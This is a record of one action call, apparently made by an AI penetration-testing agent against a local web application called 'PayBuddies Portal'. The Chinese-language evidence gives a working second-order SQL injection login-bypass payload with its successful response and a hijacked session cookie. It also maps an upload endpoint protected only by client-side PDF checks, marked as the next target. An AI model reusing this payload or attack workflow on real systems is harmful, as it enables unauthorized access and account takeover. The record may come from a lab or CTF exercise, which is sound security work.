# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 二次注入认证绕过成功 + 上传端点发现\n\n### 认证绕过 Payload\n- **URL**: POST http://127.0.0.1:32799/index.php\n- **username**: `admin' AND 1=2 UNION SELECT CONCAT(CHAR(97,100,109,105,110),CHAR(39),' OR 1=1#')#`\n- **password**: `anything`\n- **响应**: `{\"response\":\"Success\"}`\n- **Session Cookie**: `PHPSESSID=od7t89llivvqlqtqjgcgd0uv9g; path=/`\n- **原理**: 二次注入。Q1(1列 SELECT username) 通过 UNION 返回 `admin' OR 1=1#`，PHP 将该值用于 Q2 的 WHERE 子句，`#` 注释掉密码校验部分，使 Q2 始终返回行。\n\n### 上传端点规格\n- **上传接口 URL**: POST http://127.0.0.1:32799/upload.php\n- **Content-Type**: multipart/form-data\n- **文件字段 name**: `invoice`\n- **隐藏字段**: 无（无 CSRF token，无 filetype 参数）\n- **客户端校验**: JS 正则 `/\\.(\\.pdf)$/i` 仅允许 .pdf 扩展名，accept 属性 `application/pdf`\n- **页面标题**: \"PayBuddies Portal | Invoice Upload\"\n- **成功响应格式**: 待实际上传后确认（当前未测试 upload.php 的响应）","identifier":"upload_endpoint_evidence","next_movements":[{"id":"second_order_sqli_confirmed","op":"done"},{"id":"upload_endpoint_discovery","op":"done"}]}
```

